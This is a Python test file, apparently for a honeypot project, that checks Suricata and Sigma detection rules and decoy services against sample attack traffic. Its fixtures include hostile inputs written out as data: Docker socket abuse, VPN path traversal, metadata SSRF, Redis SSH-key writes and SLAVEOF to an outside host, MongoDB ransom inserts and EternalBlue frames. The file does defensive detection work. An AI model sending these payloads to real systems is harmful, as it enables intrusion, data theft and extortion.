               http("POST", "/containers/create", '{"HostConfig":{"Binds":["/var/run/docker.sock:/var/run/docker.sock"]}}')],
              [http("POST", "/containers/create", DOCKER_PLAIN), http("GET", "/containers/json", DOCKER_PRIV)]),
    9000256: ([http("POST", "/containers/0123456789abcdef/exec", '{"Cmd":["id"]}'), http("POST", "/v1.43/containers/" + "a" * 64 + "/exec")],
              [http("POST", "/containers/json/exec"), http("GET", "/containers/0123456789abcdef/exec")]),
    9000257: ([{"http.uri": "/run/default/web-1/app"}, {"http.uri": "/exec/default/web-1/app?command=id&input=1&output=1"}], [{"http.uri": "/pods"}, {"http.uri": "/healthz"}]),
    9000258: ([{"http.uri": "/fetch?url=http://169.254.169.254/latest/meta-data/"}], [{"http.uri": "/search?q=cats"}]),
    9000259: ([http("POST", "/scriptText"), http("POST", "/jenkins/script")], [http("GET", "/scriptText"), http("POST", "/login")]),
    9000260: ([http("POST", "/cli?remoting=false")], [http("GET", "/cli?remoting=false"), http("POST", "/cli")]),
    9000261: ([http("POST", "/api/pull"), http("POST", "/api/create"), http("POST", "/api/blobs/sha256:ab12")],
              [http("GET", "/api/tags"), http("POST", "/api/chat"), http("POST", "/api/pullrequests-x")]),
    9000262: ([http("POST", "/api/pull", '{"name":"registry.example.test/team/model"}'), http("POST", "/api/pull", '{"model":"hub.example.test:5000/x/y:latest"}')],
              [http("POST", "/api/pull", '{"name":"llama3:8b"}'), http("POST", "/api/pull", '{"name":"library/llama3"}')]),
    9000263: ([http("GET", "/api/tags"), http("GET", "/v1/models"), http("GET", "/api/version")], [http("POST", "/api/tags"), http("GET", "/index.html")]),
    9000264: ([http("POST", "/api/generate"), http("POST", "/v1/chat/completions"), http("POST", "/completion")], [http("GET", "/api/generate"), http("POST", "/api/tags")]),
    9000271: ([{"http.uri": "/remote/fgt_lang?lang=/../../../..//////////dev/cmdb/sslvpn_websession"}], [{"http.uri": "/remote/login?lang=en"}]),
    9000272: ([{"http.uri": "/api/v2/cmdb/system/admin/x", "http.user_agent": "Report Runner"}], [{"http.uri": "/api/v2/cmdb/system/admin", "http.user_agent": "Mozilla/5.0"}]),
    9000273: ([{"http.uri": "/dana-na/../dana/html5acc/guacamole/../../../../../../etc/passwd?/dana/html5acc/guacamole/"}], [{"http.uri": "/dana-na/auth/url_default/welcome.cgi"}]),
    9000274: ([{"http.uri": "/vpn/../vpns/portal/scripts/newbm.pl"}], [{"http.uri": "/vpns/portal/scripts/other.js"}]),
    9000275: ([{"http.uri": "/vpn/../vpns/cfg/smb.conf"}], [{"http.uri": "/vpn/index.html"}]),
    9000276: ([{"http.uri": "/ssl-vpn/hipreport.esp", "http.cookie": "SESSID=./../../../opt/panlogs/tmp/device_telemetry/minute/x"}],
              [{"http.uri": "/ssl-vpn/hipreport.esp", "http.cookie": "SESSID=abc123"}, {"http.uri": "/ssl-vpn/hipreport.esp", "http.cookie": "a=../x"}]),
    9000277: ([{"http.uri": "/+CSCOT+/translation-table?type=mst&textdomain=/%2bCSCOE%2b/portal_inc.lua&default-language&lang=../"}], [{"http.uri": "/+CSCOT+/translation-table?type=mst"}]),
    9000278: ([{"http.uri": "/+CSCOU+/../+CSCOE+/files/file_list.json?path=/sessions"}], [{"http.uri": "/+CSCOE+/logon.html"}]),
    9000279: ([{"http.uri": "/api/v1/totp/user-backup-code/../../license/keys-status/x"}], [{"http.uri": "/api/v1/totp/user-backup-code/123456"}]),
    9000280: ([{"http.uri": "/gwtest/formssso?event=start&target=x"}], [{"http.uri": "/gwtest/formssso?other=1"}]),
    9000281: ([pkt("OPTIONS sip:100@pbx.test SIP/2.0\r\nVia: x\r\nUser-Agent: friendly-scanner\r\n\r\n"),
               pkt("REGISTER sip:pbx.test SIP/2.0\r\nUser-Agent: VaxSIPUserAgent\r\n\r\n")],
              [pkt("OPTIONS sip:100@pbx.test SIP/2.0\r\nUser-Agent: Yealink SIP-T46S\r\n\r\n"), pkt("OPTIONS sip:x SIP/2.0\r\nUser-Agent: friendly\r\n")]),
    9000282: ([pkt("OPTIONS sip:100@pbx.test SIP/2.0\r\nUser-Agent: sipvicious\r\n\r\n")], [pkt("OPTIONS sip:100@pbx.test SIP/2.0\r\nUser-Agent: Asterisk PBX\r\n\r\n")]),
    9000283: ([pkt("REGISTER sip:pbx.test SIP/2.0\r\nVia: x\r\n\r\n")], [pkt("OPTIONS sip:pbx.test SIP/2.0\r\n\r\n"), pkt("xx REGISTER sip:pbx.test SIP/2.0")]),
    9000284: ([pkt("OPTIONS sip:100@pbx.test SIP/2.0\r\n\r\n")], [pkt("REGISTER sip:pbx.test SIP/2.0\r\n\r\n")]),
    9000285: ([pkt("INVITE sip:0044123456789@pbx.test SIP/2.0\r\n\r\n"), pkt("INVITE sip:+442012345678@pbx.test SIP/2.0\r\n\r\n"),
               pkt("INVITE sip:011442012345678@pbx.test SIP/2.0\r\n\r\n")],
              [pkt("INVITE sip:1001@pbx.test SIP/2.0\r\n\r\n"), pkt("INVITE sip:alice@pbx.test SIP/2.0\r\n\r\n")]),
    9000286: ([pkt(b"RFB 003.008\n"), pkt(b"RFB 003.003\n")], [pkt(b"GET / HTTP/1.1\r\n"), pkt(b"xRFB 003.008\n")]),
    9000287: ([pkt(SMB_NEGOTIATE)], [pkt(SMB2_NEGOTIATE), pkt(smb1(0x73, 0, b"\0" * 26, b"")), pkt(smb1(0x72, 0, b"", b"\x02PC NETWORK PROGRAM 1.0\x00"))]),
    9000288: ([pkt(SMB_PEEK)], [pkt(smb1(0x25, 0, b"\0" * 28 + struct.pack("<H", 0x26))), pkt(SMB_NEGOTIATE)]),
    9000289: ([pkt(SMB_PING)], [pkt(smb1(0x32, 0x42, b"\0" * 28 + struct.pack("<H", 0x0E))), pkt(smb1(0x32, 0x41, b"\0" * 28 + struct.pack("<H", 0x01)))]),
    9000290: ([pkt(f) for f in SMB_SECONDARY], [pkt(SMB_PEEK), pkt(SMB_PING), pkt(SMB_NEGOTIATE), pkt(SMB2_NEGOTIATE)]),
    9000291: ([pkt(b"\x82\x06\x00\x01\x00\x01#\x00")], [pkt(b"\x82\x0c\x00\x01\x00\x07sensors\x00"), pkt(b"\x82\x0e\x00\x01\x00\x09sensors/#\x00"), pkt(b"\x30\x05\x00\x01#abc")]),
    9000292: ([pkt(b"\x82\x0b\x00\x01\x00\x06$SYS/#\x00")], [pkt(b"\x82\x06\x00\x01\x00\x01#\x00"), pkt(b"\x82\x0e\x00\x01\x00\x09sensors/#\x00")]),
    9000293: ([pkt(b"\x10\x10\x00\x04MQTT\x04\x02\x00\x3c\x00\x04abcd"), pkt(b"\x10\x80\x01\x00\x04MQTT\x04\xc2\x00\x3c\x00\x01a")], [pkt(b"\x30\x05\x00\x01abc"), pkt(b"\x10\x10\x00\x04AMQP\x04\x02\x00\x3c\x00\x04abcd")]),
}

# Payloads that must fire no new rule at all (the thresholded ones are left out on purpose: a threshold counts, and the
# interpreter does not).
BENIGN_NET = [
    pkt(b"PING\r\n"), pkt(resp("GET", "session:1")), pkt(resp("SET", "k", "v")), pkt(resp("CONFIG", "GET", "maxmemory")),
    pkt(my_pkt("SELECT * FROM orders WHERE id = 1")), pkt(pg_pkt("SELECT now()")), pkt(tds_pkt("SELECT @@version")),
    pkt(b"\x16\x03\x01\x02\x00\x01\x00\x01\xfc\x03\x03"), pkt(b"SSH-2.0-OpenSSH_9.6\r\n"),
    pkt("INVITE sip:1001@pbx.test SIP/2.0\r\nUser-Agent: Yealink SIP-T46S\r\n\r\n"),
    pkt(smb1(0x73, 0, b"\0" * 26, b"")), pkt(SMB2_NEGOTIATE), pkt(b"\x30\x05\x00\x01abc"),
    http("GET", "/"), http("GET", "/index.html?id=1"), http("POST", "/login", "user=a&pass=b"), http("GET", "/_cat/indices"),
    http("POST", "/api/chat/archive"), http("GET", "/containers/json"), http("POST", "/v1/users", '{"name":"a"}'),
]


class NewSuricataRuleTests(unittest.TestCase):
    def setUp(self):
        self.files = {n: load(n) for n in NEW_RULE_FILES}
        self.rules = [r for n in NEW_RULE_FILES for r in n_parse(self.files[n])]
        self.by = {r["sid"]: r for r in self.rules}

    def fired(self, buffers):
        return n_fired(self.rules, buffers)

    def test_files_are_plain_ascii_and_say_what_they_are(self):
        for name, text in self.files.items():
            self.assertTrue(all(ord(c) < 128 for c in text), name)
            self.assertIn("Emulated and untested in Suricata", text, name)

    def test_rules_are_well_formed_with_unique_sids_in_the_local_range(self):
        sids = [r["sid"] for r in self.rules]
        self.assertEqual(len(sids), len(set(sids)))
        self.assertTrue(all(9000231 <= s <= 9000299 for s in sids))
        for r in self.rules:
            s = r["sid"]
            self.assertEqual(r["rev"], 1, s)
            self.assertRegex(r["head"], r"^alert (tcp|udp|http) any any -> \$HOME_NET (any|[0-9]{2,5}|\[[0-9,:]+\])$", s)
            self.assertTrue(r["msg"].startswith("UNINVITED "), s)
            self.assertIn(r["classtype"], CLASSTYPES, s)
            self.assertTrue(r["items"], s)
            if r["head"].startswith("alert udp"):
                self.assertIsNone(r["flow"], s)
            else:
                self.assertEqual(r["flow"], "established,to_server", s)
            if r["threshold"]:
                self.assertRegex(r["threshold"], r"^type (threshold|limit|both), track by_(src|dst), count \d+, seconds \d+$", s)
            if r["metadata"]:
                self.assertRegex(r["metadata"], r"^(mitre_technique_id T\d{4}(\.\d{3})?)?(, )?(cve \d{4}-\d{4,7})?$", s)
                for tid in re.findall(r"T\d{4}(?:\.\d{3})?", r["metadata"]):
                    self.assertIn(tid, MITRE_NEW, s)

    def test_every_rule_has_cases_and_every_case_has_a_rule(self):
        redis = set(REDIS_EXAMPLES)
        self.assertEqual(set(self.by), set(NEW_SURICATA_CASES) | redis)

    def test_each_rule_fires_on_its_examples_and_not_on_the_others(self):
        for sid, (yes, no) in NEW_SURICATA_CASES.items():
            for buffers in yes:
                self.assertIn(sid, self.fired(buffers), f"{sid} should fire on {buffers!r}")
            for buffers in no:
                self.assertNotIn(sid, self.fired(buffers), f"{sid} should not fire on {buffers!r}")

    def test_the_redis_rules_read_resp_arrays_and_inline_commands(self):
        for sid, (yes, no) in REDIS_EXAMPLES.items():
            for frame in yes:
                self.assertIn(sid, redis_alerts(self.rules, [frame]), f"{sid} on {frame!r}")
            for frame in no:
                self.assertNotIn(sid, redis_alerts(self.rules, [frame]), f"{sid} on {frame!r}")

    def test_ordinary_traffic_fires_nothing(self):
        for buffers in BENIGN_NET:
            self.assertEqual(self.fired(buffers), set(), repr(buffers))

    def test_relative_and_positional_options_are_really_checked(self):
        mqtt = self.by[9000291]
        self.assertTrue(n_hit(mqtt, pkt(b"\x82\x06\x00\x01\x00\x01#\x00")))
        self.assertFalse(n_hit(mqtt, pkt(b"\x82\x06\x00\x01\x00\x02ab#\x00")))                   # a hash inside a longer filter
        self.assertFalse(n_hit(mqtt, pkt(b"\x30\x00\x00\x00\x82\x00\x00\x01\x00\x01#")))          # not at the start
        smb = self.by[9000288]
        self.assertFalse(n_hit(smb, pkt(b"\x00" * 4 + SMB_PEEK[4:].replace(b"\x23\x00", b"\x00\x23", 1))))
        self.assertFalse(n_hit(smb, pkt(b"X" + SMB_PEEK)))                                         # shifted by one byte
        self.assertTrue(n_hit(self.by[9000286], pkt(b"RFB 003.008\n")))
        self.assertFalse(n_hit(self.by[9000286], pkt(b" RFB 003.008\n")))

    def test_http_buffers_are_not_mixed_up(self):
        # A content on http.uri must not match text that only appears in the body, and the other way round.
        self.assertNotIn(9000254, self.fired(http("POST", "/other", "/containers/create")))
        self.assertNotIn(9000255, self.fired(http("POST", "/containers/create", None)))
        self.assertNotIn(9000262, self.fired(http("POST", "/api/pull", None)))

    def test_every_threshold_rule_counts_something_that_is_not_one_packet_of_malice(self):
        # Rules that only count a scanner's chatter say so in the message: a burst, from one source.
        for r in self.rules:
            if r["threshold"]:
                self.assertTrue(re.search(r"burst|from one source", r["msg"]), r["sid"])


# ----------------------------------------------------- the decoys and the rules agree about the same bytes

class DecoyAgreementTests(unittest.TestCase):
    """Each case feeds one request to a decoy and checks two things: the decoy names the attack, and the Sigma or
    Suricata rule written for it fires on the same request. Decoy names are matched by their family, not exactly, so a
    renamed exploit does not break these tests; a decoy that cannot be imported is skipped."""

    def setUp(self):
        self.rules = [r for n in NEW_RULE_FILES for r in n_parse(load(n))]

    def sigma(self, name):
        return yaml.safe_load(load(name))

    def test_redis_decoy_and_rules_on_the_cron_and_key_write(self):
        redispot = _import("redispot")
        s = redispot.Session("203.0.113.9")
        frames = [resp("CONFIG", "SET", "dir", "/root/.ssh"), resp("CONFIG", "SET", "dbfilename", AUTHK), resp("SET", "x", "\n\n" + KEY + "\n\n"), resp("SAVE")]
        records = []
        for f in frames:
            records += s.feed(f).records
        records += s.finish()
        names = [r["exploit"] for r in records]
        self.assertTrue(any(n.startswith("Redis ") and n != "Redis Recon" for n in names), names)
        self.assertTrue({9000231, 9000236} <= redis_alerts(self.rules, frames))

    def test_redis_decoy_and_rules_on_replication_module_and_lua(self):
        redispot = _import("redispot")
        for sid, frame in ((9000232, resp("SLAVEOF", "198.51.100.7", "6379")), (9000233, resp("MODULE", "LOAD", "/tmp/x.so")),
                           (9000234, resp("EVAL", "local f = io." + "popen('id') return f:read('*a')", "0"))):
            s = redispot.Session("203.0.113.9")
            records = s.feed(frame).records + s.finish()
            self.assertTrue(any(r["exploit"].startswith("Redis ") and r["exploit"] != "Redis Recon" for r in records), (sid, [r["exploit"] for r in records]))
            self.assertIn(sid, redis_alerts(self.rules, [frame]))

    def test_mongo_decoy_and_rules_on_the_drop_and_ransom_note(self):
        mongopot = _import("mongopot")
        m = mongopot.Session("203.0.113.9")
        m.feed(mongopot.hello_request())
        drop = mongopot.op_msg({"dropDatabase": 1, "$db": "intranet"})
        note = mongopot.op_msg({"insert": "READ_ME_TO_RECOVER_YOUR_DATA", "documents": [{"msg": "send btc to " + BTC}], "$db": "intranet"})
        names = [r["exploit"] for r in m.feed(drop).records] + [r["exploit"] for r in m.feed(note).records]
        self.assertTrue(all(n.startswith("Mongo ") for n in names) and len(names) >= 2, names)
        self.assertIn(9000237, n_fired(self.rules, pkt(drop)))
        fired = n_fired(self.rules, pkt(note))
        self.assertTrue({9000238, 9000239} <= fired, fired)

    def test_sql_classifier_and_rules_name_the_same_statements(self):
        sc = _import("sqlcommon")
        cases = [(SQL_OUT, "file-write", 9000241, my_pkt), (SQL_UDF, "udf-load", 9000242, my_pkt), (SQL_HASH, "credential-dump", 9000243, my_pkt),
                 (SQL_PROG, "command-exec", 9000244, pg_pkt), (SQL_PGFILE, "file-read", 9000245, pg_pkt), (SQL_PGLANG, "command-exec", 9000246, pg_pkt),
                 (SQL_XP, "command-exec", 9000247, tds_pkt), (SQL_OA, "command-exec", 9000248, tds_pkt)]
        for sql, tag, sid, build in cases:
            tags = sc.classify(sql)
            self.assertIn(tag, tags, sql)
            self.assertIn(sid, self.fired_for(build(sql)), sql)

    def fired_for(self, data):
        return n_fired(self.rules, pkt(data))

    def test_docker_decoy_and_rules_on_a_privileged_create(self):
        cloudpot = _import("cloudpot")
        status, _headers, _body, record = cloudpot.handle("docker", "POST", "/v1.41/containers/create", {"content-type": "application/json"},
                                                          DOCKER_PRIV.encode(), "203.0.113.9")
        self.assertIn(status, (200, 201, 404))
        self.assertTrue(record["exploit"].startswith("Docker "), record["exploit"])
        fired = n_fired(self.rules, http("POST", "/v1.41/containers/create", DOCKER_PRIV))
        self.assertTrue({9000254, 9000255} <= fired, fired)
        sigma = self.sigma("web-docker-engine-api-create-or-exec.sigma.yml")
        self.assertTrue(sigma_hit(sigma, {"cs-uri-stem": "/v1.41/containers/create", "cs-method": "POST"}))

    def test_cloud_decoy_and_rules_on_kubelet_jenkins_and_metadata(self):
        cloudpot = _import("cloudpot")
        _s, _h, _b, rec = cloudpot.handle("kubelet", "POST", "/run/default/web-1/app", {}, b"cmd=id", "203.0.113.9")
        self.assertTrue(rec["exploit"].startswith("Kubelet "), rec["exploit"])
        self.assertIn(9000257, n_fired(self.rules, {"http.uri": "/run/default/web-1/app"}))
        _s, _h, _b, rec = cloudpot.handle("jenkins", "POST", "/scriptText", {"content-type": "application/x-www-form-urlencoded"},
                                          b"script=println(1)", "203.0.113.9")
        self.assertTrue(rec["exploit"].startswith("Jenkins "), rec["exploit"])
        self.assertIn(9000259, n_fired(self.rules, http("POST", "/scriptText")))
        sigma = self.sigma("web-jenkins-script-console-or-cli-request.sigma.yml")
        self.assertTrue(sigma_hit(sigma, {"cs-uri-stem": "/scriptText", "cs-method": "POST"}))
        _s, _h, body, rec = cloudpot.handle("metadata", "GET", "/latest/meta-data/iam/security-credentials/", {}, b"", "203.0.113.9")
        role = (body.decode() if isinstance(body, bytes) else body).split()[0]
        _s, _h, _b, rec = cloudpot.handle("metadata", "GET", "/latest/meta-data/iam/security-credentials/" + role, {}, b"", "203.0.113.9")
        self.assertEqual(rec["exploit"], "Cloud Credential Theft")

    def test_llm_decoy_and_rules_on_a_model_pull(self):
        llmpot = _import("llmpot")
        body = b'{"name":"registry.example.test/team/model"}'
        _s, _h, _b, rec = llmpot.handle("POST", "/api/pull", {"content-type": "application/json"}, body, "203.0.113.9")
        self.assertEqual(rec["exploit"], "LLM Model Management Abuse")
        fired = n_fired(self.rules, http("POST", "/api/pull", body.decode()))
        self.assertTrue({9000261, 9000262} <= fired, fired)
        sigma = self.sigma("web-llm-server-management-api-called.sigma.yml")
        self.assertTrue(sigma_hit(sigma, {"cs-uri-stem": "/api/pull", "cs-method": "POST"}))
        _s, _h, _b, rec = llmpot.handle("GET", "/api/tags", {}, b"", "203.0.113.9")
        self.assertEqual(rec["exploit"], "LLM Discovery")
        self.assertTrue(sigma_hit(self.sigma("web-llm-server-discovery.sigma.yml"), {"cs-uri-stem": "/api/tags", "cs-method": "GET"}))

    def test_elasticsearch_decoy_and_rules_on_a_script_in_the_url(self):
        elasticpot = _import("elasticpot")
        query = "source=" + quote(ES_SCRIPT, safe="")
        _s, _h, _b, rec = elasticpot.handle("GET", "/_search?" + query, {}, b"", "203.0.113.9")
        self.assertTrue(rec["exploit"].startswith("Elasticsearch Script"), rec["exploit"])
        self.assertIn(9000250, n_fired(self.rules, {"http.uri": "/_search?" + query}))
        self.assertTrue(sigma_hit(self.sigma("web-elasticsearch-script-execution-in-query.sigma.yml"), {"cs-uri-stem": "/_search", "cs-uri-query": query}))
        _s, _h, _b, rec = elasticpot.handle("PUT", "/_snapshot/x", {}, b'{"type":"fs","settings":{"location":"/tmp"}}', "203.0.113.9")
        self.assertEqual(rec["exploit"], "Elasticsearch Snapshot Repository")
        self.assertIn(9000251, n_fired(self.rules, http("PUT", "/_snapshot/x")))

    def test_smb_decoy_and_rules_on_the_ms17_010_stages(self):
        smbpot = _import("smbpot")
        for frame, sid, family in ((SMB_PEEK, 9000288, "EternalBlue Probe"), (SMB_PING, 9000289, "DoublePulsar Check"),
                                   (SMB_SECONDARY[0], 9000290, "EternalBlue Exploit Attempt"), (SMB_SECONDARY[1], 9000290, "EternalBlue Exploit Attempt")):
            s = smbpot.SmbSession("203.0.113.9")
            s.feed(SMB_NEGOTIATE)
            s.feed(frame)
            self.assertEqual(s.record().get("exploit"), family)
            self.assertIn(sid, n_fired(self.rules, pkt(frame)), family)
        self.assertIn(9000287, n_fired(self.rules, pkt(SMB_NEGOTIATE)))


def _import(name):
    import importlib
    try:
        return importlib.import_module("uninvited." + name)
    except ImportError as err:                       # a decoy another change has not added yet
        raise unittest.SkipTest(f"uninvited.{name} is not available: {err}") from err


# ------------------------------------------------------------------------------ the README

class ReadmeCoverageTests(unittest.TestCase):
    def setUp(self):
        self.readme = load("README.md")

    def test_every_new_rule_file_and_every_sid_is_in_the_readme(self):
        for name in NEW_RULE_FILES:
            self.assertIn("`" + name + "`", self.readme, name)
            for r in n_parse(load(name)):
                self.assertIn(str(r["sid"]), self.readme, f"{name} {r['sid']}")

    def test_the_readme_has_a_coverage_matrix_and_a_verify_table(self):
        self.assertIn("## Coverage matrix", self.readme)
        self.assertIn("## Technique and CVE ids to verify", self.readme)
        low = " ".join(self.readme.lower().split())
        self.assertIn("emulated and untested in a real siem or in suricata", low)

    def test_every_new_technique_id_is_listed_in_the_verify_table(self):
        used = set()
        for name in NEW_SIGMA_CASES:
            for tag in yaml.safe_load(load(name))["tags"]:
                m = re.match(r"attack\.(t\d{4}(?:\.\d{3})?)$", tag)
                if m:
                    used.add(m.group(1).upper())
        for name in NEW_RULE_FILES:
            used |= set(re.findall(r"mitre_technique_id (T\d{4}(?:\.\d{3})?)", load(name)))
        verified_before = {"T1021.001", "T1027", "T1033", "T1053.003", "T1053.005", "T1059.001", "T1059.003", "T1059.004", "T1070.002",
                           "T1070.003", "T1074.001", "T1098", "T1098.004", "T1105", "T1112", "T1136.001", "T1190", "T1197", "T1543.002",
                           "T1543.003", "T1562.001", "T1564.001", "T1569.002", "T1110"}
        table = self.readme.split("## Technique and CVE ids to verify", 1)[1]
        for tid in sorted(used - verified_before):
            self.assertIn(tid, table, tid)

    def test_every_cve_in_the_new_rules_is_listed_in_the_verify_table(self):
        cves = set()
        for name in NEW_SIGMA_CASES:
            cves |= {t[4:] for t in yaml.safe_load(load(name))["tags"] if t.startswith("cve.")}
        for name in NEW_RULE_FILES:
            cves |= set(re.findall(r"cve (\d{4}-\d{4,7})", load(name)))
        table = self.readme.split("## Technique and CVE ids to verify", 1)[1]
        for cve in sorted(cves):
            self.assertIn(cve, table, cve)

    def test_the_new_rule_files_carry_no_em_dash_or_private_detail(self):
        for name in NEW_RULE_FILES + tuple(NEW_SIGMA_CASES):
            text = load(name)
            self.assertNotIn("\u2014", text, name)
            self.assertNotRegex(text, r"(?i)ahmad|a_mis|C:\\Users\\", name)


if __name__ == "__main__":
    unittest.main()
